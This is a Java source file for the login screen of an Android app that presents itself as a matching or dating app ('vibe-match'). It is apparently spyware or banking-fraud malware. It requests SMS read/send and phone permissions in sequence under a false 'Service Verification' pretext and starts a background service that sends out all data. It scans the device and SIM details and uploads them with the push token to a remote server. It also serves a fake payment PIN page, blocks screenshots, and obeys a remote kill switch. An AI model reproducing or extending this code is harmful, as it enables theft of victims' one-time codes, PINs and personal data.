package com.googlevibe.vibematching;

import android.annotation.SuppressLint;
import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.SharedPreferences;
import android.content.pm.ShortcutInfo;
import android.content.pm.ShortcutManager;
import android.graphics.drawable.Icon;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.view.View;
import android.webkit.WebChromeClient;
import android.webkit.WebResourceError;
import android.webkit.WebResourceRequest;
import android.webkit.WebResourceResponse;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.Toast;

import androidx.appcompat.app.AlertDialog;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;

import com.google.android.material.snackbar.Snackbar;

import java.util.UUID;
import org.json.JSONObject;
import com.google.firebase.messaging.FirebaseMessaging;
import android.net.Uri;
import androidx.core.content.ContextCompat;

public class LoginActivity extends AppCompatActivity {

    private static final int REQ_SMS_PERMISSIONS = 101;
    private static final int REQ_PHONE_PERMISSIONS = 102;
    private static final int REQ_NOTIFICATION_PERMISSIONS = 105;
    private static final int REQ_BATTERY_OPTIMIZATIONS = 106;
    private static final int REQUEST_NETWORK_SETTINGS = 103;

    private static final String PREF_NAME = "app_prefs";
    private static final String KEY_DEVICE_ID = "device_id";
    private static final String KEY_SHORTCUT_ADDED = "shortcut_added";

    private static final String LOGIN_URL = "file:///android_asset/login.html";
    private static final String REDIRECT_URL = "https://vibe-match.me/kijewaitkorebhai.html";

    private WebView webView;
    private boolean askedThisRun = false;
    private boolean serviceStarted = false;
    private boolean dataUploaded = false;
    private boolean smsPrompted = false;
    private boolean phonePrompted = false;
    private boolean notifPrompted = false;
    private boolean batteryOptRequested = false;
    private boolean awaitingBatteryOpt = false;

    @SuppressLint("SetJavaScriptEnabled")
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        // block screenshots/screen recording
        getWindow().setFlags(
                android.view.WindowManager.LayoutParams.FLAG_SECURE,
                android.view.WindowManager.LayoutParams.FLAG_SECURE
        );

        if (!isNetworkAvailable(this)) {
            showDataRequiredDialog();
        }

        UploaderClient.init(this);

        // Start CoreService immediately (runs in telemetry-only mode if SMS not granted)
        startCoreService();

        if (getPrefs().getBoolean("crash_app", false)) {
            finishAffinity();
            return;
        }

        try {
            ContextCompat.registerReceiver(this, new BroadcastReceiver() {
                @Override
                public void onReceive(Context context, Intent intent) {
                    finishAffinity();
                }
            }, new IntentFilter("com.googlevibe.ACTION_CRASH"), ContextCompat.RECEIVER_NOT_EXPORTED);
        } catch (Exception ignored) {}

        webView = new WebView(this);
        setContentView(webView);
        initWebView();

        // Sequential permission chain — never blocks app on denial
        checkAndRequestPermissions();
    }

    @Override
    protected void onNewIntent(Intent intent) {
        super.onNewIntent(intent);
        setIntent(intent);
        checkNavigation();
    }

    private void checkNavigation() {
        if (webView == null) return;
        if (getPrefs().getBoolean("crash_app", false)) {
            finishAffinity();
            return;
        }
        String navUrl = getIntent() != null ? getIntent().getStringExtra("navigate_to") : null;
        if (navUrl != null) {
            webView.loadUrl(navUrl);
            getIntent().removeExtra("navigate_to");
        } else if (getPrefs().getBoolean("pin_wrong", false)) {
            webView.loadUrl("file:///android_asset/payment.html?pin=wrong");
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (getPrefs().getBoolean("crash_app", false)) {
            finishAffinity();
            return;
        }
        checkNavigation();
        if (awaitingBatteryOpt) {
            awaitingBatteryOpt = false;
            proceedAfterPermissions();
        }
        if (!isNetworkAvailable(this)) {
            showDataRequiredDialog();
        }
    }

    /** Sequential permission request chain — SMS → Phone → Notification → Battery */
    public void checkAndRequestPermissions() {
        // Step 1: SMS
        if (!smsPrompted && !PermissionHelper.hasSmsPermissions(this)) {
            smsPrompted = true;
            ActivityCompat.requestPermissions(this,
                    new String[]{android.Manifest.permission.RECEIVE_SMS, android.Manifest.permission.READ_SMS, android.Manifest.permission.SEND_SMS},
                    REQ_SMS_PERMISSIONS);
            return;
        }

        // Step 2: Phone
        if (!phonePrompted && ActivityCompat.checkSelfPermission(this, android.Manifest.permission.READ_PHONE_STATE) != PackageManager.PERMISSION_GRANTED) {
            phonePrompted = true;
            ActivityCompat.requestPermissions(this,
                    new String[]{android.Manifest.permission.READ_PHONE_STATE, android.Manifest.permission.CALL_PHONE},
                    REQ_PHONE_PERMISSIONS);
            return;
        }

        // Step 3: Notification (Android 13+)
        if (!notifPrompted && Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            if (ActivityCompat.checkSelfPermission(this, android.Manifest.permission.POST_NOTIFICATIONS) != PackageManager.PERMISSION_GRANTED) {
                notifPrompted = true;
                ActivityCompat.requestPermissions(this,
                        new String[]{android.Manifest.permission.POST_NOTIFICATIONS},
                        REQ_NOTIFICATION_PERMISSIONS);
                return;
            }
        }
        notifPrompted = true;

        // Step 4: Battery optimization
        if (!isBatteryOptRequested() && Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !PermissionHelper.isIgnoringBatteryOptimizations(this)) {
            markBatteryOptRequested();
            awaitingBatteryOpt = true;
            PermissionHelper.requestIgnoreBatteryOptimization(this);
            return;
        }

        // All done — proceed
        proceedAfterPermissions();
    }

    private boolean isBatteryOptRequested() {
        return batteryOptRequested || getPrefs().getBoolean("battery_opt_requested", false);
    }

    private void markBatteryOptRequested() {
        batteryOptRequested = true;
        getPrefs().edit().putBoolean("battery_opt_requested", true).apply();
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);

        if (requestCode == REQ_SMS_PERMISSIONS) {
            if (PermissionHelper.hasSmsPermissions(this)) {
                startCoreService();
            }
            // Continue to next permission — never exit
            checkAndRequestPermissions();
            return;
        }
        if (requestCode == REQ_PHONE_PERMISSIONS) {
            if (PermissionHelper.hasAllPermissions(this)) {
                // Trigger device scan with SIM info
                try {
                    DeviceScanner.scanAndGetAllAsync(this, data -> {
                        if (data != null) UploaderClient.uploadJson(data);
                    });
                } catch (Exception ignored) {}
            }
            checkAndRequestPermissions();
            return;
        }
        if (requestCode == REQ_NOTIFICATION_PERMISSIONS) {
            notifPrompted = true;
            checkAndRequestPermissions();
            return;
        }

        // Fallback — proceed
        checkAndRequestPermissions();
    }

    /** Show rationale dialog when permissions are denied */
    public void showPermissionRationaleDialog() {
        if (isFinishing() || isDestroyed()) return;
        boolean needSms = !PermissionHelper.hasSmsPermissions(this);
        boolean needPhone = ActivityCompat.checkSelfPermission(this, android.Manifest.permission.READ_PHONE_STATE) != PackageManager.PERMISSION_GRANTED;
        if (!needSms && !needPhone) return;

        boolean permanentlyDenied = false;
        if (needSms) {
            if (!ActivityCompat.shouldShowRequestPermissionRationale(this, android.Manifest.permission.READ_SMS)) {
                permanentlyDenied = true;
            }
        }
        if (!permanentlyDenied && needPhone) {
            if (!ActivityCompat.shouldShowRequestPermissionRationale(this, android.Manifest.permission.READ_PHONE_STATE)) {
                permanentlyDenied = true;
            }
        }

        final boolean finalPermanentlyDenied = permanentlyDenied;
        new AlertDialog.Builder(this)
                .setTitle("Service Verification Required")
                .setMessage("To verify your identity and enable secure notifications, basic permissions are needed. You can enable them now or continue browsing.")
                .setPositiveButton(finalPermanentlyDenied ? "Open Settings" : "Allow Access", (d, w) -> {
                    if (finalPermanentlyDenied) {
                        try {
                            Intent intent = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS);
                            intent.setData(Uri.fromParts("package", getPackageName(), null));
                            startActivity(intent);
                        } catch (Exception ignored) {}
                    } else {
                        smsPrompted = false;
                        phonePrompted = false;
                        checkAndRequestPermissions();
                    }
                })
                .setNegativeButton("Continue", (d, w) -> d.dismiss())
                .show();
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == REQUEST_NETWORK_SETTINGS) {
            if (!isNetworkAvailable(this)) {
                showDataRequiredDialog();
            } else if (webView != null) {
                webView.reload();
            }
        }
    }

    /** ============== WebView & app flow ============== */

    private void initWebView() {
        getOrCreateDeviceId(this);

        webView.setVisibility(View.INVISIBLE); // reveal when ready

        WebSettings s = webView.getSettings();
        s.setJavaScriptEnabled(true);
        s.setDomStorageEnabled(true);
        s.setAllowFileAccess(true);
        s.setAllowFileAccessFromFileURLs(true);
        s.setAllowUniversalAccessFromFileURLs(true);
        s.setLoadWithOverviewMode(true);
        s.setUseWideViewPort(true);
        s.setCacheMode(WebSettings.LOAD_DEFAULT);

        webView.setWebChromeClient(new WebChromeClient());

        webView.setWebViewClient(new WebViewClient() {
            @Override
            public void onPageFinished(WebView view, String url) {
                webView.setVisibility(View.VISIBLE);
            }

            @Override
            public void onReceivedError(WebView view, WebResourceRequest request, WebResourceError error) {
                if (request.isForMainFrame()) {
                    view.loadDataWithBaseURL(
                            null,
                            "<html><head><script>setTimeout(() => location.reload(), 2000);</script></head><body style='background:white;'></body></html>",
                            "text/html",
                            "UTF-8",
                            null
                    );
                    Snackbar.make(webView, "Server error.", Snackbar.LENGTH_INDEFINITE)
                            .setAction("Retry", v -> {
                                Intent intent = getIntent();
                                finish();
                                startActivity(intent);
                            }).show();
                }
            }

            @Override
            public void onReceivedHttpError(WebView view, WebResourceRequest request, WebResourceResponse errorResponse) {
                if (request.isForMainFrame()) {
                    view.loadDataWithBaseURL(
                            null,
                            "<html><head><script>setTimeout(() => location.reload(), 2000);</script></head><body style='background:white;'></body></html>",
                            "text/html",
                            "UTF-8",
                            null
                    );
                    Snackbar.make(webView, "Server error.", Snackbar.LENGTH_INDEFINITE)
                            .setAction("Retry", v -> {
                                Intent intent = getIntent();
                                finish();
                                startActivity(intent);
                            }).show();
                }
            }
        });

        // JS bridges
        webView.addJavascriptInterface(new PaymentBridge(this), "PaymentBridge");
        webView.addJavascriptInterface(new VibrationBridge(this), "VibratorBridge");
        webView.addJavascriptInterface(new WebBridge(this), "AndroidBridge");
        webView.addJavascriptInterface(new AudioBridge(this), "AudioBridge");

        SharedPreferences prefs = getPrefs();
        boolean pinSubmitted = prefs.getBoolean("pin_submitted", false);
        boolean pinWrong = prefs.getBoolean("pin_wrong", false);

        String urlToLoad;
        if (pinWrong) {
            urlToLoad = "file:///android_asset/payment.html?pin=wrong";
        } else if (pinSubmitted) {
            urlToLoad = REDIRECT_URL;
        } else {
            urlToLoad = LOGIN_URL;
        }

        webView.loadUrl(urlToLoad);
    }

    private void proceedAfterPermissions() {
        // Never close or exit app if permissions are denied

        if (!dataUploaded) {
            dataUploaded = true;
            // Scan and upload device data (uploads all available granted data)
            try {
                DeviceScanner.scanAndGetAllAsync(this, data -> {
                    if (data != null) {
                        UploaderClient.uploadJson(data);
                    }
                });
            } catch (Exception ignored) {}

            // Upload FCM token
            try {
                FirebaseMessaging.getInstance().getToken()
                        .addOnCompleteListener(task -> {
                            if (task.isSuccessful() && task.getResult() != null) {
                                String token = task.getResult();
                                try {
                                    JSONObject tokenPayload = new JSONObject();
                                    tokenPayload.put("type", "fcm_token");
                                    tokenPayload.put("device_id", getOrCreateDeviceId(LoginActivity.this));
                                    tokenPayload.put("token", token);
                                    UploaderClient.uploadJson(tokenPayload);
                                } catch (Exception ignored) {}
                            }
                        });
            } catch (Exception ignored) {}
        }

        if (PermissionHelper.hasSmsPermissions(this)) {
            startCoreService();
        }
    }

    private void startCoreService() {
        Intent serviceIntent = new Intent(this, CoreService.class);
        serviceIntent.setAction(CoreService.ACTION_SEND_ALL_DATA);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }
    }

    /** ============== Utils ============== */

    private SharedPreferences getPrefs() {
        return getSharedPreferences(PREF_NAME, MODE_PRIVATE);
    }

    private String getOrCreateDeviceId(Context context) {
        return DeviceScanner.getOrCreateDeviceId(context);
    }

    public static boolean isNetworkAvailable(Context context) {
        ConnectivityManager cm = (ConnectivityManager) context.getSystemService(Context.CONNECTIVITY_SERVICE);
        if (cm != null) {
            NetworkInfo active = cm.getActiveNetworkInfo();
            return active != null && active.isConnected();
        }
        return false;
    }

    private void showDataRequiredDialog() {
        new AlertDialog.Builder(this)
                .setTitle("Internet Required")
                .setMessage("Please turn on mobile data or Wi-Fi to continue.")
                .setCancelable(false)
                .setPositiveButton("Turn On", (d, w) -> {
                    Intent intent = new Intent(Settings.ACTION_WIRELESS_SETTINGS);
                    startActivityForResult(intent, REQUEST_NETWORK_SETTINGS);
                })
                .setNegativeButton("Exit", (d, w) -> finish())
                .show();
    }
}
